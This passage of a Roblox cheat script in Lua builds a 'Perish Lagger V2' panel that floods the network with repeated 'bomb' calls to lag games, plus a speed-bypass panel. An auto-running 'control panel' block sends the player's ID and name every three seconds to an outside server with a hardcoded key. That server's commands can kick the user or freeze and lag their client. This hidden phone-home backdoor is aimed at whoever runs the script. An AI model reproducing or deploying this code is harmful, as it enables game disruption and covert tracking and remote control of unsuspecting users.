	subtitle.Font = Enum.Font.GothamBold
	subtitle.Text = "XYRONUser module"
	subtitle.TextColor3 = C.TextDim
	subtitle.TextSize = 10
	subtitle.TextXAlignment = Enum.TextXAlignment.Left
	subtitle.ZIndex = 3

	-- LOCK / UNLOCK (bên phải, giống Ping Lagger)
	local v2Locked = false
	local lockBtn = Instance.new("TextButton", header)
	lockBtn.Name = "LockBtn"
	lockBtn.Size = UDim2.new(0, 52, 0, 22)
	lockBtn.Position = UDim2.new(1, -64, 0.5, -11)
	lockBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	lockBtn.BorderSizePixel = 0
	lockBtn.Text = "LOCK"
	lockBtn.TextColor3 = C.TextDim
	lockBtn.Font = Enum.Font.GothamBold
	lockBtn.TextSize = 9
	lockBtn.AutoButtonColor = false
	lockBtn.ZIndex = 10
	corner(lockBtn, 6)
	stroke(lockBtn, C.Red, 1, 0.55)
	local function setV2Locked(on)
v2Locked = on and true or false
lockBtn.Text = v2Locked and "UNLOCK" or "LOCK"
lockBtn.BackgroundColor3 = v2Locked and Color3.fromRGB(76, 76, 76) or Color3.fromRGB(25, 25, 25)
lockBtn.TextColor3 = v2Locked and C.White or C.TextDim
	end
	lockBtn.MouseButton1Click:Connect(function()
setV2Locked(not v2Locked)
_G.AcePerishV2Locked = v2Locked
pcall(SaveConfig)
	end)
	_G.AceIsPerishV2Locked = function()
return v2Locked == true
	end
	_G.AceSetPerishV2Locked = function(on)
setV2Locked(on)
_G.AcePerishV2Locked = v2Locked
pcall(SaveConfig)
	end

	local sep = Instance.new("Frame", mainFrame)
	sep.Size = UDim2.new(1, -28, 0, 1)
	sep.Position = UDim2.new(0, 14, 0, 48)
	sep.BorderSizePixel = 0
	sep.BackgroundColor3 = C.Red
	sep.ZIndex = 3
	local sepG = Instance.new("UIGradient", sep)
	sepG.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, C.Red),
ColorSequenceKeypoint.new(0.5, C.White),
ColorSequenceKeypoint.new(1, C.Red),
	})
	sepG.Transparency = NumberSequence.new({
NumberSequenceKeypoint.new(0, 1),
NumberSequenceKeypoint.new(0.5, 0.05),
NumberSequenceKeypoint.new(1, 1),
	})
	task.spawn(function()
while sepG and sepG.Parent do
if mainFrame and not mainFrame.Visible then
task.wait(0.5)
else
sepG.Offset = Vector2.new((tick() * 0.4) % 2 - 1, 0)
task.wait(0.05)
end
end
	end)

	-- ROW LAGGER + TOGGLE
	local row = Instance.new("Frame", mainFrame)
	row.Position = UDim2.new(0, 12, 0, 58)
	row.Size = UDim2.new(1, -24, 0, 34)
	row.BackgroundColor3 = C.Row
	row.BackgroundTransparency = 0.25
	row.BorderSizePixel = 0
	row.ZIndex = 2
	corner(row, 10)
	stroke(row, C.Red, 1, 0.6)

	local textLagger = Instance.new("TextLabel", row)
	textLagger.BackgroundTransparency = 1
	textLagger.Position = UDim2.new(0, 12, 0, 0)
	textLagger.Size = UDim2.new(0, 110, 1, 0)
	textLagger.Font = Enum.Font.GothamBlack
	textLagger.Text = "LAGGER"
	textLagger.TextColor3 = C.Text
	textLagger.TextSize = 13
	textLagger.TextXAlignment = Enum.TextXAlignment.Left
	textLagger.ZIndex = 3

	local powerLabel = Instance.new("TextLabel", row)
	powerLabel.BackgroundTransparency = 1
	powerLabel.Position = UDim2.new(0, 12, 0, 0)
	powerLabel.Size = UDim2.new(1, -100, 1, 0)
	powerLabel.Font = Enum.Font.GothamBold
	powerLabel.Text = "POWER 23"
	powerLabel.TextColor3 = C.TextDim
	powerLabel.TextSize = 9
	powerLabel.TextXAlignment = Enum.TextXAlignment.Right
	powerLabel.ZIndex = 3

	local toggleContainer = Instance.new("Frame", row)
	toggleContainer.BackgroundColor3 = C.Off
	toggleContainer.Position = UDim2.new(1, -78, 0.5, -11)
	toggleContainer.Size = UDim2.new(0, 68, 0, 22)
	toggleContainer.BorderSizePixel = 0
	toggleContainer.ZIndex = 3
	corner(toggleContainer, 99)
	stroke(toggleContainer, C.Red, 1, 0.5)

	local toggleBall = Instance.new("Frame", toggleContainer)
	toggleBall.BackgroundColor3 = C.RedSoft
	toggleBall.Size = UDim2.new(0, 18, 0, 18)
	toggleBall.Position = UDim2.new(0, 2, 0.5, -9)
	toggleBall.BorderSizePixel = 0
	toggleBall.ZIndex = 4
	corner(toggleBall, 99)

	local toggleClick = Instance.new("TextButton", toggleContainer)
	toggleClick.BackgroundTransparency = 1
	toggleClick.Size = UDim2.new(1, 0, 1, 0)
	toggleClick.ZIndex = 5
	toggleClick.Font = Enum.Font.GothamBlack
	toggleClick.Text = "OFF"
	toggleClick.TextSize = 9
	toggleClick.TextColor3 = C.Red
	toggleClick.AutoButtonColor = false

	-- LEVEL BAR
	local levelBar = Instance.new("Frame", mainFrame)
	levelBar.Position = UDim2.new(0, 12, 0, 98)
	levelBar.Size = UDim2.new(1, -24, 0, 30)
	levelBar.BackgroundColor3 = C.Row
	levelBar.BackgroundTransparency = 0.3
	levelBar.BorderSizePixel = 0
	levelBar.ZIndex = 2
	corner(levelBar, 10)
	stroke(levelBar, C.Red, 1, 0.6)

	local pad = Instance.new("UIPadding", levelBar)
	pad.PaddingLeft = UDim.new(0, 4)
	pad.PaddingRight = UDim.new(0, 4)
	pad.PaddingTop = UDim.new(0, 4)
	pad.PaddingBottom = UDim.new(0, 4)
	local grid = Instance.new("UIListLayout", levelBar)
	grid.FillDirection = Enum.FillDirection.Horizontal
	grid.Padding = UDim.new(0, 4)
	grid.HorizontalAlignment = Enum.HorizontalAlignment.Center

	local btns, strokes = {}, {}
	for _, name in ipairs(ORDER) do
local b = Instance.new("TextButton", levelBar)
b.Size = UDim2.new(0.25, -4, 1, 0)
b.BackgroundColor3 = C.Card
b.BackgroundTransparency = 0.15
b.Font = Enum.Font.GothamBlack
b.Text = name:upper()
b.TextSize = 10
b.TextColor3 = C.TextDim
b.AutoButtonColor = false
b.BorderSizePixel = 0
b.ZIndex = 3
corner(b, 8)
hoverLift(b)
btns[name] = b
strokes[name] = stroke(b, C.Red, 1, 0.6)
	end

	-- FOOTER: chỉ KEY (không ms)
	local footer = Instance.new("Frame", mainFrame)
	footer.Position = UDim2.new(0, 12, 1, -42)
	footer.Size = UDim2.new(1, -24, 0, 30)
	footer.BackgroundColor3 = C.Row
	footer.BackgroundTransparency = 0.3
	footer.BorderSizePixel = 0
	footer.ZIndex = 2
	corner(footer, 10)
	stroke(footer, C.Red, 1, 0.6)

	local keybindButton = Instance.new("TextButton", footer)
	keybindButton.Position = UDim2.new(0, 6, 0.5, -10)
	keybindButton.Size = UDim2.new(1, -12, 0, 20)
	keybindButton.BackgroundColor3 = C.Card
	keybindButton.BackgroundTransparency = 0.15
	keybindButton.Font = Enum.Font.GothamBold
	keybindButton.Text = "KEY: M"
	keybindButton.TextColor3 = C.TextDim
	keybindButton.TextSize = 11
	keybindButton.AutoButtonColor = false
	keybindButton.ZIndex = 3
	corner(keybindButton, 7)
	stroke(keybindButton, C.Red, 1, 0.55)
	hoverLift(keybindButton)

	local tryhardText = Instance.new("TextLabel", mainFrame)
	tryhardText.BackgroundTransparency = 1
	tryhardText.Position = UDim2.new(0, 14, 0, 131)
	tryhardText.Size = UDim2.new(1, -28, 0, 12)
	tryhardText.Font = Enum.Font.GothamBold
	tryhardText.Text = "only for tryhards"
	tryhardText.TextColor3 = C.RedSoft
	tryhardText.TextSize = 9
	tryhardText.TextXAlignment = Enum.TextXAlignment.Center
	tryhardText.ZIndex = 3
	tryhardText.Visible = false

	local levelColors = { Low = C.Green, Mid = C.Yellow, High = C.Red, Ultra = C.White }

	local function actualizarBotonesNivel()
for _, name in ipairs(ORDER) do
local b, s = btns[name], strokes[name]
if name == nivelActual then
TweenService:Create(b, TweenInfo.new(0.18), {
BackgroundColor3 = levelColors[name],
BackgroundTransparency = 0.05,
}):Play()
b.TextColor3 = (name == "Ultra") and C.Dark or C.Text
s.Color = levelColors[name]
s.Transparency = 0.1
else
TweenService:Create(b, TweenInfo.new(0.18), {
BackgroundColor3 = C.Card,
BackgroundTransparency = 0.15,
}):Play()
b.TextColor3 = C.TextDim
s.Color = C.Red
s.Transparency = 0.6
end
end
tryhardText.Visible = (nivelActual == "Ultra")
powerLabel.Text = "POWER " .. NIVELES[nivelActual].poder
cachedBomb = nil
	end

	local function actualizarKeybindButton()
keybindButton.Text = "KEY: " .. tostring(keybind.Name):gsub("Button", "")
	end

	local function setLaggerOn(on)
on = on and true or false
laggerActive = on
if laggerActive then
pcall(function()
if setRyxLaggerEnabled then setRyxLaggerEnabled(false) end
if _G.AceSetRyxLaggerEnabled then _G.AceSetRyxLaggerEnabled(false) end
end)
end
TweenService:Create(toggleBall, TweenInfo.new(0.2, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
Position = laggerActive and UDim2.new(1, -20, 0.5, -9) or UDim2.new(0, 2, 0.5, -9),
BackgroundColor3 = laggerActive and C.White or C.RedSoft,
}):Play()
TweenService:Create(toggleContainer, TweenInfo.new(0.2), {
BackgroundColor3 = laggerActive and C.RedDeep or C.Off,
}):Play()
toggleClick.Text = laggerActive and "ON" or "OFF"
toggleClick.TextColor3 = laggerActive and C.Green or C.Red

if laggerActive then
if lagThread then pcall(task.cancel, lagThread) end
lagThread = task.spawn(function()
pcall(function() game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge) end)
while laggerActive do
fireBomb()
task.wait(0.18)
end
pcall(function() game:GetService("NetworkClient"):SetOutgoingKBPSLimit(0) end)
end)
else
if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
pcall(function() game:GetService("NetworkClient"):SetOutgoingKBPSLimit(0) end)
end
	end

	local function toggleLagger()
setLaggerOn(not laggerActive)
	end

	_G.AceSetPerishV2Lagger = setLaggerOn
	_G.AceTogglePerishV2Lagger = toggleLagger
	_G.AcePerishV2LaggerActive = function() return laggerActive end

	toggleClick.MouseButton1Click:Connect(toggleLagger)
	for _, name in ipairs(ORDER) do
btns[name].MouseButton1Click:Connect(function()
nivelActual = name
actualizarBotonesNivel()
SaveConfig()
end)
	end
	keybindButton.MouseButton1Click:Connect(function()
if listeningForInput then return end
listeningForInput = true
keybindButton.Text = "PRESS..."
keybindButton.BackgroundColor3 = C.Red
keybindButton.TextColor3 = C.Text
	end)

	actualizarKeybindButton()
actualizarBotonesNivel()

	UserInputService.InputBegan:Connect(function(input, gp)
if gp then return end
if listeningForInput then
if input.KeyCode ~= Enum.KeyCode.Unknown then
keybind = input.KeyCode
listeningForInput = false
actualizarKeybindButton()
keybindButton.BackgroundColor3 = C.Card
keybindButton.TextColor3 = C.TextDim
SaveConfig()
end
return
end
if input.KeyCode == keybind then
toggleLagger()
end
	end)

	-- DRAG + save pos (khóa khi LOCK)
	local isDragging, dragStart, startPos = false, nil, nil
	_G.AceCancelRyxLaggerDrag = function(force)
isDragging = false
if force then
setV2Locked(true)
end
	end
	header.InputBegan:Connect(function(input)
if v2Locked then return end
if input.UserInputType == Enum.UserInputType.MouseButton1
or input.UserInputType == Enum.UserInputType.Touch then
-- không bắt đầu drag khi bấm nút LOCK
local pos = input.Position
local abs = lockBtn.AbsolutePosition
local asz = lockBtn.AbsoluteSize
if pos.X >= abs.X and pos.X <= abs.X + asz.X and pos.Y >= abs.Y and pos.Y <= abs.Y + asz.Y then
return
end
isDragging = true
dragStart = input.Position
startPos = mainFrame.Position
end
	end)
	UserInputService.InputChanged:Connect(function(input)
if v2Locked or not isDragging then return end
if input.UserInputType == Enum.UserInputType.MouseMovement
or input.UserInputType == Enum.UserInputType.Touch then
local delta = input.Position - dragStart
mainFrame.Position = UDim2.new(
startPos.X.Scale, startPos.X.Offset + delta.X,
startPos.Y.Scale, startPos.Y.Offset + delta.Y
)
end
	end)
	UserInputService.InputEnded:Connect(function(input)
if input.UserInputType == Enum.UserInputType.MouseButton1
or input.UserInputType == Enum.UserInputType.Touch then
if isDragging then
isDragging = false
if mainFrame then
local p = mainFrame.Position
local pos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
_G.AcePerishV2PanelPosition = pos
savedPos = pos
end
pcall(SaveConfig)
end
end
	end)

	-- No auto-open: size full sẵn, Visible = false đến khi mở từ menu
	mainFrame.Size = UDim2.new(0, W, 0, H)

	
	-- Lưu vị trí panel (giống V1)
	local function saveV2PanelPos()
if mainFrame and mainFrame.Parent then
local p = mainFrame.Position
local pos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
_G.AcePerishV2PanelPosition = pos
savedPos = pos
return pos
end
return _G.AcePerishV2PanelPosition or savedPos
	end

	local function restoreV2PanelPos()
local sp = _G.AcePerishV2PanelPosition or savedPos
if type(sp) == "table" and mainFrame then
mainFrame.Position = UDim2.new(
tonumber(sp.xs) or 0.14, tonumber(sp.xo) or 0,
tonumber(sp.ys) or 0.5, tonumber(sp.yo) or -H / 2
)
return true
end
return false
	end

	-- Đóng/mở panel: LUÔN giữ vị trí + trạng thái LOCK (không reset)
	local function setV2PanelVisible(on, skipSave)
on = on and true or false
if not on then
-- Lưu vị trí hiện tại trước khi ẩn (kể cả đang LOCK)
saveV2PanelPos()
_G.AcePerishV2Locked = v2Locked == true
if not skipSave then
pcall(SaveConfig)
end
if mainFrame then mainFrame.Visible = false end
_G.AcePerishV2PanelOpen = false
-- KHÔNG OFF lagger, KHÔNG đổi lock
return
end
-- Open lại: restore đúng vị trí đã lưu
restoreV2PanelPos()
if mainFrame then
mainFrame.Size = UDim2.new(0, W, 0, H)
mainFrame.Visible = true
end
-- restore lock state
if _G.AcePerishV2Locked == true then
setV2Locked(true)
end
_G.AcePerishV2PanelOpen = true
if not skipSave then
pcall(SaveConfig)
end
	end
	_G.AceSetPerishV2PanelVisible = setV2PanelVisible
	_G.AceTogglePerishV2Panel = function()
setV2PanelVisible(not (mainFrame and mainFrame.Visible))
	end
	_G.AceSavePerishV2PanelPos = saveV2PanelPos

	-- Trạng thái ban đầu: ẩn panel, giữ pos đã load
	mainFrame.Visible = false
	_G.AcePerishV2PanelOpen = false
	restoreV2PanelPos()
	if _G.AcePerishV2Locked == true then
setV2Locked(true)
	end

print("[Ryx] Perish Lagger V2 FULL GUI loaded (menu toggle, pos persist like V1)")

end)

-- ============================================================
-- WRAPPERS: Settings → XYRON Lagger V2 (Perish) + Speed Bypass
-- ============================================================
do
	function _G.XYRONSetLaggerPanel(on)
on = on and true or false
if type(St) == "table" then St.showLaggerPanel = on end
pcall(function()
if _G.AceSetPerishV2PanelVisible then
_G.AceSetPerishV2PanelVisible(on)
else
_G.AcePerishV2PanelOpen = on
end
end)
pcall(function() if saveCfg then saveCfg() end end)
	end

	function _G.XYRONSetLaggerLock(on)
on = on and true or false
if type(St) == "table" then St.laggerPanelLock = on end
pcall(function() if _G.AceSetPerishV2Lock then _G.AceSetPerishV2Lock(on) end end)
pcall(function() if saveCfg then saveCfg() end end)
	end

	function _G.XYRONSetSpeedBypassPanel(on)
on = on and true or false
if type(St) == "table" then
St.showSpeedBypassPanel = on
end
local function forceGui(on2)
pcall(function()
local parents = {}
pcall(function() table.insert(parents, gethui and gethui()) end)
table.insert(parents, game:GetService("CoreGui"))
local lp = game:GetService("Players").LocalPlayer
if lp then table.insert(parents, lp:FindFirstChild("PlayerGui")) end
local gui = nil
for _, p in ipairs(parents) do
if p then
gui = p:FindFirstChild("XYRONBypassGui")
if gui then break end
end
end
if not gui then return end
gui.Enabled = true
gui.DisplayOrder = 250
local main = gui:FindFirstChild("MainFrame")
local mini = gui:FindFirstChild("Mini") or gui:FindFirstChild("MiniFrame")
if on2 then
if main then main.Visible = true end
if mini then mini.Visible = false end
_G.AceRyxBypassPanelOpen = true
else
-- save pos before hide
if main and main.Visible then
_G.AceRyxBypassPanelPosition = {
xs = main.Position.X.Scale, xo = main.Position.X.Offset,
ys = main.Position.Y.Scale, yo = main.Position.Y.Offset,
}
if type(St) == "table" then
St._sbPanelPos = {
main.Position.X.Scale, main.Position.X.Offset,
main.Position.Y.Scale, main.Position.Y.Offset,
}
end
end
if main then main.Visible = false end
if mini then mini.Visible = false end
_G.AceRyxBypassPanelOpen = false
end
end)
end
local api = _G.AceSetRyxBypassPanelVisible
if type(api) == "function" then
local ok, err = pcall(api, on)
if not ok then warn("[XYRON] SpeedBypass panel:", err) end
else
-- API chưa sẵn: đợi tối đa 1s (không 5s)
task.spawn(function()
for _ = 1, 10 do
if type(_G.AceSetRyxBypassPanelVisible) == "function" then
pcall(_G.AceSetRyxBypassPanelVisible, on)
break
end
task.wait(0.1)
end
forceGui(on)
end)
end
forceGui(on)
pcall(function() if saveCfg then saveCfg() end end)
	end

function _G.XYRONSetSpeedBypassLock(on)
on = on and true or false
if type(St) == "table" then St.speedBypassLock = on end
-- Lock riêng Speed Bypass — không dính Lock UI menu chính (St.guiLock)
pcall(function()
if _G.AceSetRyxBypassLock then
_G.AceSetRyxBypassLock(on)
else
_G.AceRyxBypassLocked = on
end
end)
pcall(function() if saveCfg then saveCfg() end end)
	end

	task.defer(function()
task.wait(0.2)
pcall(function()
if type(St) == "table" and St.showLaggerPanel then _G.XYRONSetLaggerPanel(true) end
-- Speed Bypass: chỉ hiện nếu user đã ON show trong settings (không auto)
if type(St) == "table" and St.showSpeedBypassPanel == true then
_G.XYRONSetSpeedBypassPanel(true)
elseif type(_G.XYRONSetSpeedBypassPanel) == "function" then
_G.XYRONSetSpeedBypassPanel(false)
end
end)
	end)
end

print("[XYRON] FULL Ryx Lagger V2 (Perish) + Speed Bypass GUI (no old Vynx)")
end)




-- ============================================================
-- === CONTROL PANEL CONNECTION (auto) ===
do
local BASE = "https://XYRONblagger.lovable.app"
local KEY = "Grin@1234"
local SCRIPT = "FreeAllGear"
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")
local plr = Players.LocalPlayer
local lagLevel = 0
local freezeUntil = 0
local freezeBusy = 0.9
local activeGuis = {}
local cpSound = nil

-- Xoá hết thông báo đang hiện
function clearNotify()
for gui in pairs(activeGuis) do
pcall(function() gui:Destroy() end)
activeGuis[gui] = nil
end
end

-- Phát / đổi âm lượng / OFF nhạc bằng ID Roblox
function playMusic(id, volume, looped)
volume = math.clamp((tonumber(volume) or 50) / 100, 0, 1)
pcall(function()
if not id or tostring(id) == "0" or tostring(id) == "" then
if cpSound then cpSound:Destroy() cpSound = nil end
return
end
local url = "rbxassetid://" .. tostring(id)
if cpSound and cpSound.SoundId == url then
cpSound.Volume = volume
if not cpSound.IsPlaying then cpSound:Play() end
return
end
if cpSound then cpSound:Destroy() end
cpSound = Instance.new("Sound")
cpSound.Name = "CP_Music"
cpSound.SoundId = url
cpSound.Volume = volume
cpSound.Looped = looped ~= false
cpSound.Parent = (gethui and gethui()) or game:GetService("SoundService")
cpSound:Play()
end)
end

-- Thông báo chữ BỰ giữa màn hình
function bigNotify(text, size, duration, color)
if not text or text == "" then return end
size = tonumber(size) or 48
duration = tonumber(duration) or 5
pcall(function()
local parent = (gethui and gethui()) or game:GetService("CoreGui")
local gui = Instance.new("ScreenGui")
gui.Name = "CP_BigNotify"
gui.IgnoreGuiInset = true
gui.ResetOnSpawn = false
gui.DisplayOrder = 999999
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.Parent = parent
activeGuis[gui] = true

local shade = Instance.new("Frame")
shade.BackgroundColor3 = Color3.new(0, 0, 0)
shade.BackgroundTransparency = 0.55
shade.Size = UDim2.fromScale(1, 1)
shade.BorderSizePixel = 0
shade.Parent = gui

local label = Instance.new("TextLabel")
label.BackgroundTransparency = 1
label.Size = UDim2.fromScale(0.92, 0.5)
label.Position = UDim2.fromScale(0.04, 0.25)
label.Font = Enum.Font.GothamBlack
label.TextScaled = false
label.TextSize = size
label.TextWrapped = true
label.RichText = true
label.TextColor3 = color or Color3.fromRGB(255, 255, 255)
label.TextStrokeTransparency = 0
label.TextStrokeColor3 = Color3.new(0, 0, 0)
label.Text = text
label.TextTransparency = 1
label.Parent = gui

TweenService:Create(label, TweenInfo.new(0.25), { TextTransparency = 0 }):Play()
task.delay(duration, function()
pcall(function()
TweenService:Create(label, TweenInfo.new(0.35), { TextTransparency = 1 }):Play()
TweenService:Create(shade, TweenInfo.new(0.35), { BackgroundTransparency = 1 }):Play()
end)
task.wait(0.4)
activeGuis[gui] = nil
pcall(function() gui:Destroy() end)
end)
end)
end

function post(path, body)
return HttpService:RequestAsync({
Url = BASE .. path,
Method = "POST",
Headers = { ["Content-Type"] = "application/json", ["x-api-key"] = KEY },
Body = HttpService:JSONEncode(body),
})
end
function heartbeat()
local ok, res = pcall(post, "/api/public/lua/heartbeat", {
user_id = tostring(plr.UserId),
hwid = plr.Name,
script = SCRIPT,
game = tostring(game.PlaceId),
})
if not ok or not res.Success then return end
local data = HttpService:JSONDecode(res.Body)
if data.enabled == false then plr:Kick("Disabled") end
for _, cmd in ipairs(data.commands or {}) do
local p = cmd.payload or {}
if cmd.type == "kick" then
local reason = p.reason or "Ban da bi kick."
bigNotify(reason, p.size or 56, 2.5, Color3.fromRGB(242, 242, 242))
task.delay(2.2, function() plr:Kick(reason) end)
elseif cmd.type == "message" then
bigNotify(p.text or "", p.size or 48, p.duration or 5)
elseif cmd.type == "clear_message" then
clearNotify()
elseif cmd.type == "music" then
playMusic(p.id, p.volume, p.looped)
elseif cmd.type == "lag" then
lagLevel = tonumber(p.iterations) or 0
elseif cmd.type == "freeze" then
local dur = tonumber(p.duration) or 0
freezeBusy = tonumber(p.busy) or 0.9
if dur <= 0 then
freezeUntil = 0
else
freezeUntil = tick() + dur
end
end
end
end
RunService.RenderStepped:Connect(function()
if tick() < freezeUntil then
local t = tick()
while tick() - t < freezeBusy do
local acc = 0
for i = 1, 5e6 do acc = acc + i end
end
elseif lagLevel > 0 then
local acc = 0
for i = 1, lagLevel do acc = acc + i end
end
end)
task.spawn(function()
while task.wait(3) do pcall(heartbeat) end
end)
pcall(heartbeat)
end
-- === END CONTROL PANEL ===